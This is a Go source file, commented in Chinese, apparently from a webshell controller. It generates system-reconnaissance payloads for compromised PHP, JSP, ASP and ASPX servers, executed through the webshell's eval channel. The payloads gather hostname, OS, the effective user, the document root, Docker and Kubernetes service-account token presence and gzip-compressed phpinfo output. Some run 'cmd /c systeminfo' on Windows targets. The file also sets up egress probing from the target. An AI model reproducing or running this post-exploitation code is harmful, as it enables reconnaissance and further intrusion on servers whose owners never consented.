// Package sysinfo 是系统信息业务（对等 Java GUI SysInfoPanel 的探测逻辑 + web SystemInfoController）：
// 目标端系统信息（PHP/JSP/ASP 用原文脚本，ASPX/ASMX/ASHX 走 csgen.Sysinfo）、phpinfo、出网探测（ping/DNS）。
//
// 与 Java 的差异（有意，见 stage7 计划 §3）：
//   - Java web 把 PHP/JSP/ASP 的 sysinfo 脚本当 shell 命令下发（包在 shell_exec 里，实际不可用）；
//     Go 版按 GUI sendScript 的语义用 RawPayload 原文直发（这是能工作的路径）。
//   - ping/DNS 走目标端命令（GUI 语义）；Java web 是服务端本地探测。
package sysinfo

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"io"
	"regexp"
	"strings"

	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/model"
)

const (
	markStart  = "===SYSINFO_START==="
	markEnd    = "===SYSINFO_END==="
	phpStart   = "===PHPINFO_HTML_START==="
	phpEnd     = "===PHPINFO_HTML_END==="
	phpGzStart = "===PHPINFO_GZ==="
	phpGzEnd   = "===PHPINFO_GZ_END==="
)

// RunFn 是执行抽象：cmd+rawPayload 二选一（rawPayload 非空时原文直发）。
type RunFn func(ctx context.Context, cmd string, rawPayload string) (out string, ok bool)

// Info 是 /api/sysinfo 的结果（对等 Java web 返回体）。
type Info struct {
	Success  bool   `json:"success"`
	Info     string `json:"info"`
	InfoHTML string `json:"infoHtml,omitempty"`
	Message  string `json:"message,omitempty"`
}

// ProbeResult 是 ping/dns 探测结果。
type ProbeResult struct {
	Success   bool   `json:"success"`
	Reachable bool   `json:"reachable"`
	Message   string `json:"message"`
	// Items 是逐目标明细（新版出网探测；旧调用方可忽略）。
	Items []EgressItem `json:"items,omitempty"`
	// Caps 是目标机实际可用的探测手段（stream_socket_client / curl / ping ...）。
	Caps string `json:"caps,omitempty"`
}

// Fetch 读取目标系统信息（含 PHP 的 phpinfo）。
func Fetch(ctx context.Context, card *model.Card, run RunFn) Info {
	typ := strings.ToUpper(strings.TrimSpace(card.Type))
	windowsTarget := isWindowsTarget(card, typ)
	var cmd, raw string
	switch typ {
	case "PHP":
		raw = PHPScript()
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			raw = jpsexec.Call(jpsexec.OpSys)
			break
		}
		if windowsTarget {
			raw = JSPSysteminfoScript()
		} else {
			raw = JSPScript()
		}
	case "ASP":
		if windowsTarget {
			raw = ASPSysteminfoScript()
		} else {
			raw = ASPScript()
		}
	case "ASPX", "ASMX", "ASHX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			raw = jpsexec.CallDotNet(jpsexec.OpSys)
			break
		}
		if windowsTarget {
			cmd = "sysinfo-full"
		} else {
			cmd = "sysinfo"
		}
	default: // 其它类型：走结构化 C# 代码生成
		cmd = "sysinfo"
	}

	out, ok := run(ctx, cmd, raw)
	if !ok {
		return Info{Success: false, Message: "执行失败：目标无响应"}
	}

	info := extractBetween(out, markStart, markEnd)
	html := extractBetweenLast(out, phpStart, phpEnd)
	// gzip 包装只出现在 phpinfo 段开头；phpinfo 变量表会回显 payload 源码，
	// 其中也可能含有 GZ 标记字样，不能按“包含”判定。
	if strings.HasPrefix(strings.TrimSpace(html), phpGzStart) {
		if decoded, err := gunzipBase64(extractBetween(html, phpGzStart, phpGzEnd)); err == nil {
			html = decoded
		} else {
			html = ""
		}
	}
	if info == "" && html == "" {
		// 兜底：剥标签 + 截 500（对等 Java web）
		info = trim500(stripTags(out))
	}
	if info == "" && html == "" {
		return Info{Success: false, Message: "无法解析系统信息输出"}
	}
	return Info{Success: true, Info: info, InfoHTML: html}
}

// isWindowsTarget 对齐 Java SysInfoPanel.isSysinfoTargetWindows：
// ASP/ASPX/ASMX/ASHX 恒为 Windows；JSP 看卡片/探测结果；PHP 走脚本自身。
func isWindowsTarget(card *model.Card, typ string) bool {
	switch typ {
	case "ASP", "ASPX", "ASMX", "ASHX":
		return true
	case "JSP":
		return connection.DetectOS(card).IsWindows()
	default:
		return false
	}
}

// ---------------------------------------------------------------------------
// 原文脚本（只含代码，不含 <?php / <% 等开闭标记——webshell 的 eval 通道直接执行）
// ---------------------------------------------------------------------------

// PHPScript 是 PHP 系统信息 + phpinfo 合并脚本。
//
// phpinfo 输出通常 70–100KB；有 gzip 时先压缩再 base64，显著缩小帧和 HTTP body
// （v2 时代还用于绕开 65535 上限，v3 4 字节 LEN 后保留以降低流量）。
func PHPScript() string {
	n := "chr(10)"
	return "$__df=','.str_replace(' ','',(string)((function_exists('ini_get'))?@ini_get('disable_functions'):'')).',';" +
		"function __asp_f($n){global $__df;return function_exists($n)&&stripos($__df,','.$n.',')===false;}" +
		// 同探针：get_current_user() 是脚本属主，不是进程有效用户；优先 posix euid。
		"function __asp_u(){if(__asp_f('posix_geteuid')&&__asp_f('posix_getpwuid')){$p=@posix_getpwuid(@posix_geteuid());if(is_array($p)&&isset($p['name']))return $p['name'];}return __asp_f('get_current_user')?@get_current_user():'unknown';}" +
		"echo '===SYSINFO_START==='." + n + ";" +
		"echo 'Hostname: '." + "php_uname('n')." + n + ";" +
		"echo 'OS: '." + "php_uname('s').' '.php_uname('r')." + n + ";" +
		"echo 'User: '.__asp_u()." + n + ";" +
		"echo 'PHP: '." + "PHP_VERSION." + n + ";" +
		"echo 'Server: '." + "(isset($_SERVER['SERVER_SOFTWARE'])?$_SERVER['SERVER_SOFTWARE']:'unknown')." + n + ";" +
		"echo 'DocRoot: '." + "(isset($_SERVER['DOCUMENT_ROOT'])?$_SERVER['DOCUMENT_ROOT']:'unknown')." + n + ";" +
		"echo 'Arch: '." + "php_uname('m')." + n + ";" +
		"echo 'TempDir: '." + "(function_exists('sys_get_temp_dir')?sys_get_temp_dir():'unknown')." + n + ";" +
		"echo 'Extensions: '." + "count(get_loaded_extensions()).' loaded'." + n + ";" +
		"echo 'MemoryLimit: '." + "ini_get('memory_limit')." + n + ";" +
		"echo 'MaxExecTime: '." + "ini_get('max_execution_time').'s'." + n + ";" +
		"echo 'UploadSize: '." + "ini_get('upload_max_filesize')." + n + ";" +
		"echo 'Docker: '." + "(file_exists('/.dockerenv')?'yes':'no')." + n + ";" +
		"echo 'K8s: '." + "(file_exists('/var/run/secrets/kubernetes.io/serviceaccount/token')?'yes':'no')." + n + ";" +
		"echo '===SYSINFO_END==='." + n + ";" +
		"echo '===PHPINFO_HTML_START==='." + n + ";" +
		"if(function_exists('phpinfo')){" +
		"if(function_exists('gzencode')&&function_exists('ob_start')&&function_exists('ob_get_clean')){" +
		"ob_start();phpinfo();$s=ob_get_clean();" +
		"echo '===PHPINFO_GZ==='.base64_encode(gzencode($s,6)).'===PHPINFO_GZ_END===';" +
		"}else{phpinfo();}}" +
		"echo '===PHPINFO_HTML_END===';"
}

// JSPScript 是 JSP 系统信息脚本（JSP 代码，输出的都是 out.print）。
func JSPScript() string {
	print := `out.print("`
	return print + markStart + `\n");` +
		print + `Hostname: " + java.net.InetAddress.getLocalHost().getHostName() + "\n");` +
		print + `OS: " + System.getProperty("os.name") + " " + System.getProperty("os.version") + " " + System.getProperty("os.arch") + "\n");` +
		print + `User: " + System.getProperty("user.name") + "\n");` +
		print + `UserHome: " + System.getProperty("user.home") + "\n");` +
		print + `UserDir: " + System.getProperty("user.dir") + "\n");` +
		print + `Java: " + System.getProperty("java.version") + "\n");` +
		print + `JavaHome: " + System.getProperty("java.home") + "\n");` +
		`try{` + print + `Server: " + application.getServerInfo() + "\n");}catch(Throwable __e){}` +
		print + `TempDir: " + System.getProperty("java.io.tmpdir") + "\n");` +
		print + `Cores: " + Runtime.getRuntime().availableProcessors() + "\n");` +
		`Runtime __rt = Runtime.getRuntime();` +
		`long __tm = __rt.totalMemory() / 1024 / 1024;` +
		`long __fm = __rt.freeMemory() / 1024 / 1024;` +
		`long __mm = __rt.maxMemory() / 1024 / 1024;` +
		print + `Memory: total:" + __tm + "MB, free:" + __fm + "MB, max:" + __mm + "MB\n");` +
		print + `Docker: " + (new java.io.File("/.dockerenv").exists() ? "yes" : "no") + "\n");` +
		print + `K8s: " + (new java.io.File("/var/run/secrets/kubernetes.io/serviceaccount/token").exists() ? "yes" : "no") + "\n");` +
		print + markEnd + `\n");`
}

// JSPSysteminfoScript 是 Windows 目标上跑 systeminfo 的 JSP 脚本（对齐 Java getJspSysteminfoScript）。
func JSPSysteminfoScript() string {
	print := `out.print("`
	return print + markStart + `\n");` +
		`try {` +
		`java.lang.Process __p = java.lang.Runtime.getRuntime().exec("cmd /c systeminfo");` +
		`java.io.BufferedReader __br = new java.io.BufferedReader(new java.io.InputStreamReader(__p.getInputStream()));` +
		`String __line;` +
		`while ((__line = __br.readLine()) != null) { out.print(__line + "\n"); }` +
		`__p.waitFor();` +
		`java.io.BufferedReader __ebr = new java.io.BufferedReader(new java.io.InputStreamReader(__p.getErrorStream()));` +
		`while ((__line = __ebr.readLine()) != null) { out.print("[STDERR]" + __line + "\n"); }` +
		`} catch (Exception __e) { out.print("ERR:" + __e.getMessage() + "\n"); }` +
		print + markEnd + `\n");`
}

// ASPScript 是 ASP 系统信息脚本（VBScript 原文，结构化字段）。
func ASPScript() string {
	nl := ` & vbCrLf`
	return `On Error Resume Next` +
		`Response.Write "` + markStart + `"` + nl +
		`Set __sh = Server.CreateObject("WScript.Shell")` +
		`Response.Write "Hostname: " & __sh.ExpandEnvironmentStrings("%COMPUTERNAME%")` + nl +
		`Response.Write "OS: " & __sh.ExpandEnvironmentStrings("%OS%")` + nl +
		`Response.Write "User: " & __sh.ExpandEnvironmentStrings("%USERNAME%")` + nl +
		`Response.Write "Server: " & Request.ServerVariables("SERVER_SOFTWARE")` + nl +
		`Response.Write "DocRoot: " & Server.MapPath("/")` + nl +
		`Response.Write "Script: " & Request.ServerVariables("SCRIPT_NAME")` + nl +
		`Response.Write "Method: " & Request.ServerVariables("REQUEST_METHOD")` + nl +
		`Response.Write "Remote: " & Request.ServerVariables("REMOTE_ADDR")` + nl +
		`Response.Write "Arch: " & __sh.ExpandEnvironmentStrings("%PROCESSOR_ARCHITECTURE%")` + nl +
		`Response.Write "TempDir: " & __sh.ExpandEnvironmentStrings("%TEMP%")` + nl +
		`Response.Write "` + markEnd + `"` + nl
}

// ASPSysteminfoScript 是 Windows 目标上跑 systeminfo 的 ASP 脚本（对齐 Java getAspSysteminfoScript）。
//
// Eval 上下文硬约束（同 Java 注释）：整段必须是单条表达式、不能用 Function/Sub、
// 所有 If 必须用块形式，否则解析器 500。
func ASPSysteminfoScript() string {
	return `Response.CodePage = 936:` +
		`Response.Charset = "GB2312":` +
		`Response.Write "` + markStart + `" & vbCrLf:` +
		`Dim oShell, oExec, line:` +
		`Set oShell = CreateObject("WScript.Shell"):` +
		`Set oExec = oShell.Exec("%COMSPEC% /c systeminfo"):` +
		`Do While oExec.Status = 0:` +
		`  Do While Not oExec.StdOut.AtEndOfStream:` +
		`    line = oExec.StdOut.ReadLine:` +
		`    If Err.Number <> 0 Then:` +
		`      Exit Do:` +
		`    End If:` +
		`    If Len(line) > 0 Then:` +
		`      Response.Write line & vbCrLf:` +
		`    End If:` +
		`  Loop:` +
		`  If oExec.StdOut.AtEndOfStream Then:` +
		`    Exit Do:` +
		`  End If:` +
		`Loop:` +
		`Do While Not oExec.StdOut.AtEndOfStream:` +
		`  line = oExec.StdOut.ReadLine:` +
		`  If Err.Number <> 0 Then:` +
		`    Exit Do:` +
		`  End If:` +
		`  If Len(line) > 0 Then:` +
		`    Response.Write line & vbCrLf:` +
		`  End If:` +
		`Loop:` +
		`If Not oExec.StdErr.AtEndOfStream Then:` +
		`  Response.Write "[STDERR]" & vbCrLf & oExec.StdErr.ReadAll():` +
		`End If:` +
		`Response.Write "` + markEnd + `": `
}

// ---------------------------------------------------------------------------
// 出网探测（环境自适应，见 egress.go）
// ---------------------------------------------------------------------------

// Ping 对一组目标做出网连通性探测（TCP/HTTP/ICMP 自适应，一次请求打完所有目标）。
func Ping(ctx context.Context, card *model.Card, run RunFn, targets []string) ProbeResult {
	ping, _ := EgressProbe(ctx, card, run, targets, nil)
	return ping
}

// DNS 对一组目标做域名解析探测（PHP/JSP/.NET 内置解析器优先，命令仅兜底）。
func DNS(ctx context.Context, card *model.Card, run RunFn, targets []string) ProbeResult {
	_, dns := EgressProbe(ctx, card, run, nil, targets)
	return dns
}

// ---------------------------------------------------------------------------
// 解析工具
// ---------------------------------------------------------------------------

// extractBetween 取两标记之间的正文（去左侧换行）。
func extractBetween(s, a, b string) string {
	i := strings.Index(s, a)
	if i < 0 {
		return ""
	}
	rest := s[i+len(a):]
	j := strings.Index(rest, b)
	if j < 0 {
		return ""
	}
	return strings.TrimLeft(strings.TrimSpace(rest[:j]), "\r\n")
}

// extractBetweenLast 同 extractBetween，但结束标记取最后一次出现。
// phpinfo 会把请求 payload 回显在变量表里，payload 源码中的结束标记不能当正文结束。
func extractBetweenLast(s, a, b string) string {
	i := strings.Index(s, a)
	if i < 0 {
		return ""
	}
	rest := s[i+len(a):]
	j := strings.LastIndex(rest, b)
	if j < 0 {
		return ""
	}
	return strings.TrimLeft(strings.TrimSpace(rest[:j]), "\r\n")
}

// gunzipBase64 解 PHP 端 gzencode+base64 的 phpinfo 包装。
func gunzipBase64(s string) (string, error) {
	raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(s))
	if err != nil {
		return "", err
	}
	zr, err := gzip.NewReader(bytes.NewReader(raw))
	if err != nil {
		return "", err
	}
	defer zr.Close()
	b, err := io.ReadAll(io.LimitReader(zr, 8<<20))
	if err != nil {
		return "", err
	}
	return string(b), nil
}

var tagRe = regexp.MustCompile(`(?s)<[^>]*>`)

// stripTags 剥 HTML 标签（对等 Java web 的兜底）。
func stripTags(s string) string {
	return strings.TrimSpace(tagRe.ReplaceAllString(s, " "))
}

// trim500 截 500 字符（对等 Java web 的兜底长度）。
func trim500(s string) string {
	if len(s) > 500 {
		return s[:500]
	}
	return s
}
